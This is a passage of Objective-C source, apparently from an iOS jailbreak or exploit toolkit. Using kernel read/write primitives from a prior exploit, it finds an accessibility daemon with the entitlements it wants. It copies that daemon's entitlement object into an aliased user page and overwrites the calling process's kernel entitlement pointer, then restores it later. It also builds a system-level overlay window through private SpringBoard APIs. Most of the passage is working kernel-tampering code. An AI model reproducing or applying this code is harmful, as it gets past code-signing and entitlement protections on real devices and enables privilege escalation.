        if (!name.length) continue;
        if (!byName[name]) byName[name] = process;
    }
    NSMutableArray<NSString *> *candidates = [NSMutableArray array];
    if (requestedDonor.length) {
        if (byName[requestedDonor]) [candidates addObject:requestedDonor];
    }
    NSArray<NSString *> *preferred = @[
        @"assistivetouchd", @"AccessibilityUIServer", @"axassetsd",
        @"SpringBoard", @"backboardd", @"Preferences",
        @"assistivecontrolsd", @"VoiceOver", @"SwitchControl",
    ];
    for (NSString *name in preferred) {
        if (byName[name] && ![candidates containsObject:name])
            [candidates addObject:name];
    }
    for (NSString *name in byName) {
        NSString *lower = name.lowercaseString;
        if ([lower containsString:@"accessib"] ||
            [lower containsString:@"assistive"] ||
            [lower hasPrefix:@"ax"] || [lower containsString:@"axassets"]) {
            if (![candidates containsObject:name]) [candidates addObject:name];
        }
    }
    if (namesOut) [namesOut addObjectsFromArray:candidates];
    return @{@"candidates": candidates, @"processes": byName};
}

NSDictionary<NSString *, id> *KREBorrowEntitlements(NSString *donorName,
                                                    KRELogBlock log,
                                                    NSString **error) {
    if (error) *error = nil;
    KREHostedEmit(log,
        @"=== Borrow entitlements begin (pid=%d) log=%@ ===",
        getpid(), KREHostedLogPath());
    if (!krw_is_ready()) {
        NSString *message = @"KRW is not initialized; run the exploit first";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }
    if (gKREHOEntitlementsPatched) {
        KREHostedEmit(log,
            @"entitlements already borrowed from %@ pid=%@; restoring previous redirect before re-borrow",
            gKREHODonorName ?: @"?", gKREHODonorPID ?: @0);
        NSString *restoreError = nil;
        if (!KRERestoreEntitlements(log, &restoreError)) {
            NSString *message = [NSString stringWithFormat:
                @"could not restore previous entitlement redirect before re-borrow: %@",
                restoreError ?: @"unknown"];
            if (error) *error = message;
            KREHostedEmit(log, @"borrow failed: %@", message);
            return @{@"success": @NO, @"error": message};
        }
    }

    KREHOCSBlobInfo selfBlob;
    KREHOChain selfChain;
    NSString *probeError = nil;
    memset(&selfBlob, 0, sizeof(selfBlob));
    memset(&selfChain, 0, sizeof(selfChain));
    NSDictionary *selfProbe = KREHOProbeSelf(log, NO, &selfBlob, &selfChain,
                                             &probeError);
    if (!selfProbe || !selfBlob.entitlements.valid) {
        NSString *message = probeError ?:
            @"this process has no OSEntitlements object (cs_blob entitlements missing)";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }
    KREHOSelfEntitlements selfEnts = selfBlob.entitlements;
    KREHostedEmit(log,
        @"self: cs_blob=%@ csb_entitlements_field=+0x%x H=%@ R=%@ H+0x10_raw=%@",
        KREHOHex(selfChain.csBlob.canonical),
        selfBlob.csbEntitlementsFieldOffset,
        KREHOHex(selfEnts.H.canonical), KREHOHex(selfEnts.R.canonical),
        KREHOHex(selfEnts.hReadOnlyRaw));

    // Capture current self csops XML for before/after comparison.
    int xmlRC = 0, xmlErrno = 0;
    NSString *beforeXML = KREHOCSOPSEntitlementsXML(getpid(), &xmlRC, &xmlErrno);
    gKREHOOriginalXML = beforeXML ?: @"";
    KREHostedEmit(log,
        @"csops before: rc=%d errno=%d xml_len=%lu hostingKey=%d xml=%@",
        xmlRC, xmlErrno, (unsigned long)beforeXML.length,
        [beforeXML containsString:KREHOWindowHostingEntitlement] ? 1 : 0,
        KREHostedOneLine(beforeXML.length > 400 ?
            [beforeXML substringToIndex:400] : beforeXML));

    NSMutableArray<NSString *> *candidateNames = [NSMutableArray array];
    NSDictionary *donorList = nil;
    @try {
        donorList = KREHOBuildDonorList(donorName, candidateNames);
    } @catch (NSException *exception) {
        NSString *message = [NSString stringWithFormat:
            @"process snapshot exception %@: %@", exception.name,
            exception.reason ?: @"(no reason)"];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }
    NSDictionary *byName = donorList[@"processes"];
    if (![byName isKindOfClass:NSDictionary.class]) {
        NSString *message = donorList[@"error"] ?: @"process list failed";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }
    if (candidateNames.count) {
        KREHostedEmit(log, @"donor candidates (%lu): %@",
                      (unsigned long)candidateNames.count,
                      [candidateNames componentsJoinedByString:@", "]);
    } else {
        KREHostedEmit(log,
            @"no donor candidates: assistivetouchd / accessibility processes are not running");
    }

    NSMutableArray<NSDictionary *> *probed = [NSMutableArray array];
    NSDictionary *chosen = nil;
    KREHOSelfEntitlements donorEnts;
    memset(&donorEnts, 0, sizeof(donorEnts));
    NSString *chosenName = nil;
    NSNumber *chosenPid = nil;
    NSString *chosenKeySummary = @"keys=?";

    for (NSString *name in candidateNames) {
        NSDictionary *process = byName[name];
        if (!process) continue;
        NSNumber *pidNumber = process[@"pid"];
        uint64_t procCanonical = 0, procAccess = 0;
        NSString *procHex = process[@"proc"];
        if ([procHex isKindOfClass:NSString.class]) {
            KREHOPointer procPtr = {0};
            if (KREHODecodePointer(KREHOReadHexUInt64(procHex), &procPtr)) {
                procCanonical = procPtr.canonical;
                procAccess = procPtr.access;
            }
        }
        KREHOCSBlobInfo donorBlob;
        memset(&donorBlob, 0, sizeof(donorBlob));
        NSDictionary *probe = KREHOProbePID(name, pidNumber.intValue,
                                            procCanonical, procAccess,
                                            log, NO, &donorBlob, NULL);
        BOOL hasKey = [probe[@"has_hosting_key"] boolValue];
        int rc = 0, err = 0;
        NSString *xml = KREHOCSOPSEntitlementsXML(pidNumber.intValue, &rc, &err);
        BOOL xmlHasKey = [xml containsString:KREHOWindowHostingEntitlement];
        NSMutableDictionary *entry = [probe mutableCopy] ?:
            [NSMutableDictionary dictionary];
        entry[@"csops_rc"] = @(rc);
        entry[@"csops_errno"] = @(err);
        entry[@"csops_has_hosting_key"] = @(xmlHasKey);
        [probed addObject:entry];
        NSString *keySummary = KREHOKeySummary(probe);
        KREHostedEmit(log,
            @"donor probe %@ pid=%d: hasKey=%d csopsKey=%d hasH=%d H=%@ R=%@ %@",
            name, pidNumber.intValue, hasKey, xmlHasKey,
            [probe[@"has_osentitlements"] boolValue], probe[@"H"] ?: @"-",
            probe[@"R"] ?: @"-", keySummary);
        if (hasKey && donorBlob.entitlements.valid) {
            chosen = probe;
            donorEnts = donorBlob.entitlements;
            chosenName = name;
            chosenPid = pidNumber;
            chosenKeySummary = keySummary;
            break;
        }
    }
    if (!chosen) {
        NSString *message = [NSString stringWithFormat:
            @"no running donor with '%@' entitlement found (probed: %@). Enable AssistiveTouch (Settings > Accessibility > Touch > AssistiveTouch) so assistivetouchd runs, or pass a donor name explicitly.",
            KREHOWindowHostingEntitlement,
            candidateNames.count ?
                [candidateNames componentsJoinedByString:@", "] : @"none"];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message, @"probed": probed,
                 @"candidates": [candidateNames copy] ?: @[]};
    }
    KREHostedEmit(log,
        @"chosen donor %@ pid=%@ H=%@ R=%@ %@",
        chosenName, chosenPid, KREHOHex(donorEnts.H.canonical),
        KREHOHex(donorEnts.R.canonical), chosenKeySummary);

    // Read the donor ReadOnly object (0xF0 bytes).
    uint8_t donorRBytes[KREHOReadOnlySize];
    if (!KREHORead(donorEnts.R.access, donorRBytes, sizeof(donorRBytes))) {
        NSString *message = @"donor OSEntitlementsReadOnly read failed";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }
    KREHostedEmit(log,
        @"donor R bytes: size=0x%zx owner=0x%016llx der=0x%016llx..0x%016llx blob_e0=0x%016llx",
        sizeof(donorRBytes), *(uint64_t *)(donorRBytes + 0x00),
        *(uint64_t *)(donorRBytes + 0x30), *(uint64_t *)(donorRBytes + 0x38),
        *(uint64_t *)(donorRBytes + 0xE0));

    // Read our current ReadOnly owner raw value so the back-reference keeps
    // the same top-byte/PAC representation as AMFI expects.
    uint8_t selfRHead[8] = {0};
    BOOL haveSelfHead = KREHORead(selfEnts.R.access, selfRHead, sizeof(selfRHead));
    uint64_t selfOwnerRaw = haveSelfHead ? *(uint64_t *)selfRHead : 0;
    uint64_t fakeOwner = (selfOwnerRaw & ~0x3ffffffffffULL) |
        (selfEnts.H.canonical & 0x3ffffffffffULL);
    KREHostedEmit(log,
        @"R owner rewrite: self_owner_raw=0x%016llx -> fake_owner_raw=0x%016llx (self H=0x%016llx)",
        selfOwnerRaw, fakeOwner, selfEnts.H.canonical);

    // Allocate a page-aligned user buffer; the physical page is exposed at a
    // kernel physical-aperture VA that AMFI can dereference directly.
    void *buffer = mmap(NULL, gKREHOFakeReadOnlyBufferSize,
                        PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    if (buffer == MAP_FAILED) {
        NSString *message = [NSString stringWithFormat:
            @"mmap fake ReadOnly buffer failed (errno %d)", errno];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }
    memset(buffer, 0, gKREHOFakeReadOnlyBufferSize);
    memcpy(buffer, donorRBytes, sizeof(donorRBytes));
    *(uint64_t *)buffer = fakeOwner;

    uint64_t alias = 0, physical = 0;
    NSString *aliasError = nil;
    if (!KREPMApertureAliasForUserAddress(getpid(), (uint64_t)(uintptr_t)buffer,
                                          &alias, &physical, &aliasError)) {
        munmap(buffer, gKREHOFakeReadOnlyBufferSize);
        NSString *message = [NSString stringWithFormat:
            @"aperture alias for fake ReadOnly failed: %@",
            aliasError ?: @"unknown"];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }
    // Verify the kernel aperture alias reads back our fake object. No kernel
    // pointer has been modified at this point, so munmap on failure is safe.
    uint8_t verify[KREHOReadOnlySize];
    if (!KREHORead(alias, verify, sizeof(verify)) ||
        memcmp(verify, buffer, sizeof(verify)) != 0) {
        munmap(buffer, gKREHOFakeReadOnlyBufferSize);
        NSString *message = @"aperture alias readback mismatch";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }
    KREHostedEmit(log,
        @"fake ReadOnly ready: user=%p pa=0x%llx apertureAlias=0x%llx size=0x%zx owner=0x%llx selfH=0x%llx alias_readback=OK",
        buffer, physical, alias, sizeof(donorRBytes), fakeOwner,
        selfEnts.H.canonical);

    // Patch H+0x10 (OSEntitlements::readOnly) to the aperture alias.
    uint64_t fieldAddress = selfEnts.H.access + 0x10;
    uint64_t originalRaw = 0;
    if (!KREHORead64Raw(fieldAddress, &originalRaw)) {
        munmap(buffer, gKREHOFakeReadOnlyBufferSize);
        NSString *message = @"read of H+0x10 before patch failed";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }
    KREHostedEmit(log,
        @"kwrite #1: addr=0x%016llx (self H+0x10) size=8 old=0x%016llx new=0x%016llx",
        fieldAddress, originalRaw, alias);
    uint64_t aliasValue = alias;
    int writeStatus = krw_kwritebuf(fieldAddress, &aliasValue,
                                    sizeof(aliasValue));
    if (writeStatus != KRWStatusOK) {
        munmap(buffer, gKREHOFakeReadOnlyBufferSize);
        NSString *message = [NSString stringWithFormat:
            @"write of H+0x10 failed (status=%d): %@",
            writeStatus, krw_last_error()];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }
    uint64_t readback = 0;
    BOOL readbackOK = KREHORead64Raw(fieldAddress, &readback) &&
        readback == aliasValue;
    KREHostedEmit(log,
        @"kwrite #1 result: status=%d readback=0x%016llx expected=0x%016llx ok=%d",
        writeStatus, readback, aliasValue, readbackOK ? 1 : 0);
    if (!readbackOK) {
        // The write may have landed even though the readback disagreed. Put
        // the original pointer back before unmapping the page H+0x10 could
        // now reference.
        int rollbackStatus = krw_kwritebuf(fieldAddress, &originalRaw,
                                           sizeof(originalRaw));
        uint64_t rollbackReadback = 0;
        BOOL rollbackOK = rollbackStatus == KRWStatusOK &&
            KREHORead64Raw(fieldAddress, &rollbackReadback) &&
            rollbackReadback == originalRaw;
        KREHostedEmit(log,
            @"kwrite #1 rollback: status=%d readback=0x%016llx expected=0x%016llx ok=%d fake_page=%s",
            rollbackStatus, rollbackReadback, originalRaw,
            rollbackOK ? 1 : 0,
            rollbackOK ? "unmapped" : "kept-mapped");
        if (rollbackOK) {
            munmap(buffer, gKREHOFakeReadOnlyBufferSize);
        }
        NSString *message = [NSString stringWithFormat:
            @"H+0x10 readback mismatch (got 0x%llx expected 0x%llx, rollback=%@)",
            readback, aliasValue, rollbackOK ? @"ok" : @"failed"];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message};
    }

    gKREHOSelfH = selfEnts.H;
    gKREHOSelfEntitlements = selfEnts;
    gKREHOSelfOriginalHReadOnlyRaw = originalRaw;
    gKREHOFakeReadOnlyBuffer = buffer;
    gKREHOFakeReadOnlyAlias = alias;
    gKREHOFakeReadOnlyPhysical = physical;
    gKREHODonorName = [chosenName copy];
    gKREHODonorPID = chosenPid;
    gKREHODonorKeySummary = [chosenKeySummary copy];
    gKREHOEntitlementsPatched = YES;

    // Verify via csops: XML should now reflect the donor's entitlements.
    int afterRC = 0, afterErrno = 0;
    NSString *afterXML = KREHOCSOPSEntitlementsXML(getpid(), &afterRC, &afterErrno);
    gKREHOPatchedXML = afterXML ?: @"";
    BOOL xmlHasKey = [afterXML containsString:KREHOWindowHostingEntitlement];
    KREHostedEmit(log,
        @"csops after: rc=%d errno=%d xml_len=%lu hostingKey=%d",
        afterRC, afterErrno, (unsigned long)afterXML.length,
        xmlHasKey ? 1 : 0);
    if (afterXML.length) {
        KREHostedEmit(log, @"csops XML after patch: %@",
            KREHostedOneLine([afterXML substringToIndex:
                MIN((NSUInteger)1200, afterXML.length)]));
    }
    if (error && !xmlHasKey) {
        *error = @"csops XML does not contain the window-hosting entitlement after patch";
    }
    KREHostedEmit(log,
        @"=== Borrow entitlements end: patched=1 xmlHasKey=%d alias=0x%016llx donor=%@ ===",
        xmlHasKey ? 1 : 0, alias, chosenName ?: @"?");
    return @{
        @"success": @(xmlHasKey),
        @"entitlements_patched": @YES,
        @"xml_has_hosting_key": @(xmlHasKey),
        @"donor": chosenName ?: @"",
        @"donor_pid": chosenPid ?: @0,
        @"donor_keys": chosenKeySummary,
        @"donor_probed": probed,
        @"candidates": [candidateNames copy] ?: @[],
        @"self_H": KREHOHex(selfEnts.H.canonical),
        @"self_R": KREHOHex(selfEnts.R.canonical),
        @"original_readonly_raw": KREHOHex(originalRaw),
        @"fake_readonly_alias": KREHOHex(alias),
        @"fake_readonly_physical": KREHOHex(physical),
        @"fake_readonly_owner": KREHOHex(fakeOwner),
        @"csops_before": gKREHOOriginalXML ?: @"",
        @"csops_after": afterXML ?: @"",
        @"error": xmlHasKey ? @"" :
            @"csops XML does not contain the window-hosting entitlement after patch",
    };
}

static uint64_t KREHOReadHexUInt64(NSString *text) {
    if (!text.length) return 0;
    const char *utf8 = text.UTF8String;
    if (!utf8) return 0;
    return strtoull(utf8, NULL, 16);
}

BOOL KRERestoreEntitlements(KRELogBlock log, NSString **error) {
    if (error) *error = nil;
    if (!gKREHOEntitlementsPatched) {
        KREHostedEmit(log,
            @"=== Restore entitlements: nothing to restore (not patched) ===");
        return YES;
    }
    if (!krw_is_ready()) {
        NSString *message = @"KRW is not initialized; cannot restore entitlements";
        if (error) *error = message;
        KREHostedEmit(log, @"restore failed: %@", message);
        return NO;
    }
    KREHostedEmit(log,
        @"=== Restore entitlements begin (pid=%d donor=%@ pid=%@) ===",
        getpid(), gKREHODonorName ?: @"?", gKREHODonorPID ?: @0);
    uint64_t fieldAddress = gKREHOSelfH.access + 0x10;
    uint64_t currentRaw = 0;
    BOOL haveCurrent = KREHORead64Raw(fieldAddress, &currentRaw);
    uint64_t original = gKREHOSelfOriginalHReadOnlyRaw;
    KREHostedEmit(log,
        @"kwrite #2: addr=0x%016llx (self H+0x10) size=8 current=%s0x%016llx new=0x%016llx",
        fieldAddress, haveCurrent ? "" : "(read-failed) ", currentRaw, original);
    int writeStatus = krw_kwritebuf(fieldAddress, &original, sizeof(original));
    if (writeStatus != KRWStatusOK) {
        NSString *message = [NSString stringWithFormat:
            @"restore H+0x10 write failed (status=%d): %@",
            writeStatus, krw_last_error()];
        if (error) *error = message;
        KREHostedEmit(log, @"restore failed: %@", message);
        return NO;
    }
    uint64_t readback = 0;
    BOOL readbackOK = KREHORead64Raw(fieldAddress, &readback) &&
        readback == original;
    KREHostedEmit(log,
        @"kwrite #2 result: status=%d readback=0x%016llx expected=0x%016llx ok=%d",
        writeStatus, readback, original, readbackOK ? 1 : 0);
    if (!readbackOK) {
        NSString *message = [NSString stringWithFormat:
            @"restore H+0x10 readback mismatch (got 0x%llx expected 0x%llx)",
            readback, original];
        if (error) *error = message;
        KREHostedEmit(log, @"restore failed: %@", message);
        return NO;
    }
    gKREHOEntitlementsPatched = NO;
    if (gKREHOFakeReadOnlyBuffer) {
        KREHostedEmit(log,
            @"munmap fake ReadOnly page: user=%p size=0x%zx apertureAlias=0x%016llx",
            gKREHOFakeReadOnlyBuffer, gKREHOFakeReadOnlyBufferSize,
            gKREHOFakeReadOnlyAlias);
        munmap(gKREHOFakeReadOnlyBuffer, gKREHOFakeReadOnlyBufferSize);
        gKREHOFakeReadOnlyBuffer = NULL;
    }
    gKREHOFakeReadOnlyAlias = 0;
    gKREHOFakeReadOnlyPhysical = 0;
    gKREHODonorName = nil;
    gKREHODonorPID = nil;
    gKREHODonorKeySummary = nil;

    int rc = 0, err = 0;
    NSString *xml = KREHOCSOPSEntitlementsXML(getpid(), &rc, &err);
    BOOL stillKey = [xml containsString:KREHOWindowHostingEntitlement];
    KREHostedEmit(log,
        @"csops after restore: rc=%d errno=%d xml_len=%lu hostingKey=%d",
        rc, err, (unsigned long)xml.length, stillKey ? 1 : 0);
    KREHostedEmit(log,
        @"restored H+0x10 to 0x%016llx (entitlements back to original); === Restore end ===",
        original);
    return YES;
}

// ---------------------------------------------------------------------------
// Hosted overlay window (main thread)
// ---------------------------------------------------------------------------

static BOOL gKREHostedVisible = NO;
static BOOL gKREHostedInteractive = NO;
static int gKREHostedTicks = 0;
static int gKREHostedTaps = 0;
static unsigned int gKREHostedContextID = 0;
static double gKREHostedLevel = 10000010.0;
static KRELogBlock gKREHostedLogger = nil;
static UILabel *gKREHostedLabel = nil;
static UIView *gKREHostedPanel = nil;
static NSTimer *gKREHostedTimer = nil;
static UITapGestureRecognizer *gKREHostedTapRecognizer = nil;
static id gKREHostedTapTarget = nil;
static id gKREHostingController = nil;

@interface KRWHostedWindow : UIWindow
@end

@implementation KRWHostedWindow
+ (BOOL)_isSystemWindow { return YES; }
- (BOOL)_isWindowServerHostingManaged { return NO; }
// TrollSpeed returns YES for pass-through mode and NO for interactive mode.
- (BOOL)_ignoresHitTest { return !gKREHostedInteractive; }
- (BOOL)_isSecure { return YES; }
- (BOOL)_shouldCreateContextAsSecure { return YES; }
- (UIView * _Nullable)hitTest:(CGPoint)point
                    withEvent:(UIEvent * _Nullable)event {
    if (!gKREHostedInteractive) return nil;
    UIView *view = [super hitTest:point withEvent:event];
    UIView *rootView = self.rootViewController.view;
    if (view == self || view == rootView) return nil;
    return view;
}
@end

static KRWHostedWindow *gKREHostedWindow = nil;

static void KREHostedRefreshLabel(void) {
    if (!gKREHostedLabel) return;
    gKREHostedLabel.text = [NSString stringWithFormat:@"KRW\n#%d\nT%d",
                            gKREHostedTicks, gKREHostedTaps];
}

@interface KREHostedTapTarget : NSObject
- (void)handleHostedPanelTap;
@end

@implementation KREHostedTapTarget
- (void)handleHostedPanelTap {
    gKREHostedTaps++;
    KREHostedRefreshLabel();
    KREHostedEmit(gKREHostedLogger,
        @"hosted panel TAP #%d window=%p contextId=%u interactive=%d",
        gKREHostedTaps, (__bridge void *)gKREHostedWindow,
        gKREHostedContextID, gKREHostedInteractive ? 1 : 0);
    if (!gKREHostedPanel) return;
    UIColor *original = gKREHostedPanel.backgroundColor;
    gKREHostedPanel.backgroundColor =
        [UIColor colorWithRed:1.0 green:1.0 blue:0.25 alpha:0.98];
    __weak UIView *weakPanel = gKREHostedPanel;
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW,
                                 (int64_t)(0.18 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        weakPanel.backgroundColor = original;
    });
}
@end

static void KREHostedTick(NSTimer *timer) {
    (void)timer;
    gKREHostedTicks++;
    KREHostedRefreshLabel();
    if (gKREHostedTicks <= 5 || (gKREHostedTicks % 10) == 0) {
        KREHostedEmit(gKREHostedLogger,
            @"hosted tick #%d window=%p hidden=%d contextId=%u taps=%d",
            gKREHostedTicks, (__bridge void *)gKREHostedWindow,
            gKREHostedWindow ? (int)gKREHostedWindow.hidden : -1,
            gKREHostedContextID, gKREHostedTaps);
    }
}

static UIScene *KREHostedActiveScene(void) {
    UIApplication *app = UIApplication.sharedApplication;
    UIScene *fallback = nil;
    for (UIScene *scene in app.connectedScenes) {
        if (scene.activationState == UISceneActivationStateForegroundActive)
            return scene;
        if (!fallback) fallback = scene;
    }
    return fallback;
}

static BOOL KREHostedShowOnMain(KRELogBlock log, NSString **error) {
    if (!NSThread.isMainThread) {
        __block BOOL ok = NO;
        __block NSString *blockError = nil;
        dispatch_sync(dispatch_get_main_queue(), ^{
            NSString *innerError = nil;
            ok = KREHostedShowOnMain(log, &innerError);
            blockError = innerError;
        });
        if (!ok && error) *error = blockError;
        return ok;
    }
    gKREHostedLogger = log;
    KREHostedEmit(log, @"--- Hosted window setup begin (main thread) ---");
    KREHostedEmit(log,
        @"entitlements before window: patched=%d donor=%@ pid=%@ interactive=%d (_ignoresHitTest=%d)",
        gKREHOEntitlementsPatched ? 1 : 0, gKREHODonorName ?: @"none",
        gKREHODonorPID ?: @0, gKREHostedInteractive ? 1 : 0,
        gKREHostedInteractive ? 0 : 1);
    if (gKREHostedVisible && gKREHostedWindow) {
        gKREHostedWindow.hidden = NO;
        KREHostedEmit(log,
            @"hosted window already visible (window=%p contextId=%u)",
            (__bridge void *)gKREHostedWindow, gKREHostedContextID);
        return YES;
    }

    // SBSAccessibilityWindowHostingController lives in SpringBoardServices.
    void *handle = dlopen(
        "/System/Library/PrivateFrameworks/SpringBoardServices.framework/SpringBoardServices",
        RTLD_NOW);
    KREHostedEmit(log, @"dlopen SpringBoardServices handle=%p err=%s", handle,
                  handle ? "none" : (dlerror() ?: "unknown"));
    Class hostingClass = objc_getClass("SBSAccessibilityWindowHostingController");
    if (!hostingClass) {
        hostingClass = NSClassFromString(
            @"SBSAccessibilityWindowHostingController");
    }
    KREHostedEmit(log, @"SBSAccessibilityWindowHostingController class=%p",
                  hostingClass);
    if (!hostingClass) {
        if (error) {
            *error = @"SBSAccessibilityWindowHostingController class not found";
        }
        return NO;
    }

    CGRect screen = UIScreen.mainScreen.bounds;
    UIScene *scene = KREHostedActiveScene();
    KRWHostedWindow *window = nil;
    if ([scene isKindOfClass:UIWindowScene.class]) {
        window = [[KRWHostedWindow alloc]
            initWithWindowScene:(UIWindowScene *)scene];
    }
    if (!window) window = [[KRWHostedWindow alloc] initWithFrame:screen];
    window.frame = screen;
    window.backgroundColor = [UIColor clearColor];
    window.windowLevel = gKREHostedLevel;
    window.hidden = NO;
    window.userInteractionEnabled = YES;
    window.accessibilityIdentifier = @"KRWHostedWindow";

    UIViewController *root = [[UIViewController alloc] init];
    root.view.frame = screen;
    root.view.backgroundColor = [UIColor clearColor];
    root.view.userInteractionEnabled = gKREHostedInteractive;

    // TrollSpeed-style pass-through HUD window with a bright, obvious 56x56
    // panel so it is easy to spot over Home / other apps.
    CGFloat panelSize = 56.0;
    CGFloat panelX = MAX(12.0, screen.size.width - panelSize - 12.0);
    CGFloat panelY = 150.0;
    if (panelY + panelSize > screen.size.height - 12.0) {
        panelY = MAX(12.0, screen.size.height - panelSize - 12.0);
    }
    UIView *panel = [[UIView alloc] initWithFrame:
        CGRectMake(panelX, panelY, panelSize, panelSize)];
    panel.backgroundColor =
        [UIColor colorWithRed:0.15 green:0.95 blue:0.35 alpha:0.95];
    panel.layer.cornerRadius = 10.0;
    panel.layer.borderWidth = 2.0;
    panel.layer.borderColor =
        [UIColor colorWithRed:0.02 green:0.15 blue:0.05 alpha:1.0].CGColor;
    panel.clipsToBounds = YES;
    panel.userInteractionEnabled = gKREHostedInteractive;
    panel.accessibilityIdentifier = @"KRWHostedPanel";

    UILabel *label = [[UILabel alloc] initWithFrame:
        CGRectInset(panel.bounds, 2.0, 2.0)];
    label.autoresizingMask = UIViewAutoresizingFlexibleWidth |
        UIViewAutoresizingFlexibleHeight;
    label.numberOfLines = 3;
    label.textAlignment = NSTextAlignmentCenter;
    label.textColor = [UIColor colorWithRed:0.02 green:0.10 blue:0.03 alpha:1.0];
    label.backgroundColor = [UIColor clearColor];
    label.font = [UIFont monospacedSystemFontOfSize:11.0
                                             weight:UIFontWeightHeavy];
    label.adjustsFontSizeToFitWidth = YES;
    label.minimumScaleFactor = 0.5;
    label.userInteractionEnabled = NO;
    label.text = [NSString stringWithFormat:@"KRW\n#%d\nT%d",
                  gKREHostedTicks, gKREHostedTaps];
    [panel addSubview:label];

    if (!gKREHostedTapTarget) {
        gKREHostedTapTarget = [[KREHostedTapTarget alloc] init];
    }
    UITapGestureRecognizer *tap = [[UITapGestureRecognizer alloc]
        initWithTarget:gKREHostedTapTarget
                action:@selector(handleHostedPanelTap)];
    tap.numberOfTapsRequired = 1;
    [panel addGestureRecognizer:tap];

    [root.view addSubview:panel];
    window.rootViewController = root;
    [window makeKeyAndVisible];

    gKREHostedWindow = window;
    gKREHostedLabel = label;
    gKREHostedPanel = panel;
    gKREHostedTapRecognizer = tap;
    gKREHostedVisible = YES;
    KREHostedEmit(log,
        @"KRWHostedWindow created: window=%p frame=%@ level=%.0f panel=%@ scene=%p keyWindow=%d",
        (__bridge void *)window, NSStringFromCGRect(window.frame),
        window.windowLevel, NSStringFromCGRect(panel.frame),
        (__bridge void *)scene, window.isKeyWindow ? 1 : 0);

    unsigned int contextID = 0;
    SEL contextSel = NSSelectorFromString(@"_contextId");
    BOOL respondsContext = [window respondsToSelector:contextSel];
    KREHostedEmit(log, @"UIWindow respondsToSelector:_contextId = %d",
                  respondsContext ? 1 : 0);
    if (respondsContext) {
        NSMethodSignature *signature =
            [window methodSignatureForSelector:contextSel];
        if (signature) {
            NSInvocation *invocation = [NSInvocation
                invocationWithMethodSignature:signature];
            invocation.target = window;
            invocation.selector = contextSel;
            [invocation invoke];
            if (signature.methodReturnLength == sizeof(unsigned int)) {
                [invocation getReturnValue:&contextID];
            } else {
                KREHostedEmit(log,
                    @"_contextId methodReturnLength=%lu (expected %zu)",
                    (unsigned long)signature.methodReturnLength,
                    sizeof(unsigned int));
            }
        } else {
            KREHostedEmit(log, @"_contextId has no method signature");
        }
    } else {
        @try {
            contextID = [[window valueForKey:@"_contextId"] unsignedIntValue];
        } @catch (__unused NSException *exception) {
            contextID = 0;
        }
    }
    gKREHostedContextID = contextID;
    KREHostedEmit(log, @"window _contextId resolved = %u (window=%p)",
                  contextID, (__bridge void *)window);

    id controller = [[hostingClass alloc] init];
    gKREHostingController = controller;
    SEL registerSel = NSSelectorFromString(@"registerWindowWithContextID:atLevel:");
    BOOL respondsRegister =
        controller && [controller respondsToSelector:registerSel];
    BOOL invoked = NO;
    if (respondsRegister) {
        NSMethodSignature *signature =
            [NSMethodSignature signatureWithObjCTypes:"v@:Id"];
        if (signature) {
            NSInvocation *invocation = [NSInvocation
                invocationWithMethodSignature:signature];
            invocation.target = controller;
            invocation.selector = registerSel;
            unsigned int argumentContextID = contextID;
            double argumentLevel = window.windowLevel;
            [invocation setArgument:&argumentContextID atIndex:2];
            [invocation setArgument:&argumentLevel atIndex:3];
            [invocation invoke];
            invoked = YES;
        }
    }
    KREHostedEmit(log,
        @"registerWindowWithContextID:atLevel: controller=%p responds=%d contextId=%u level=%.0f invoked=%d",
        (__bridge void *)controller, respondsRegister ? 1 : 0, contextID,
        window.windowLevel, invoked ? 1 : 0);

    if (!gKREHostedTimer) {
        gKREHostedTimer = [NSTimer timerWithTimeInterval:1.0 repeats:YES
                                                   block:^(NSTimer *timer) {
            KREHostedTick(timer);
        }];
        [[NSRunLoop mainRunLoop] addTimer:gKREHostedTimer
                                   forMode:NSRunLoopCommonModes];
    }

    if (!invoked || contextID == 0) {
        NSString *message = !invoked ?
            @"SBSAccessibilityWindowHostingController registration unavailable" :
            @"UIWindow _contextId returned 0";
        if (error) *error = message;
        KREHostedEmit(log, @"hosted window registration incomplete: %@",
                      message);
        return NO;
    }
    KREHostedEmit(log, @"--- Hosted window setup end (registered) ---");
    return YES;
}

static void KREHostedStopOnMain(void) {
    if (!NSThread.isMainThread) {
        dispatch_sync(dispatch_get_main_queue(), ^{
            KREHostedStopOnMain();
        });
        return;
    }
    KREHostedEmit(gKREHostedLogger, @"--- Hosted window stop begin ---");
    if (gKREHostedTimer) {
        [gKREHostedTimer invalidate];
        gKREHostedTimer = nil;
    }
    if (gKREHostingController && gKREHostedContextID != 0) {
        SEL unregisterSel = NSSelectorFromString(@"unregisterWindowWithContextID:");
        BOOL responds = [gKREHostingController respondsToSelector:unregisterSel];
        BOOL invoked = NO;
        if (responds) {
            NSMethodSignature *signature = [gKREHostingController
                methodSignatureForSelector:unregisterSel];
            if (signature) {
                NSInvocation *invocation = [NSInvocation
                    invocationWithMethodSignature:signature];
                invocation.target = gKREHostingController;
                invocation.selector = unregisterSel;
                unsigned int contextID = gKREHostedContextID;
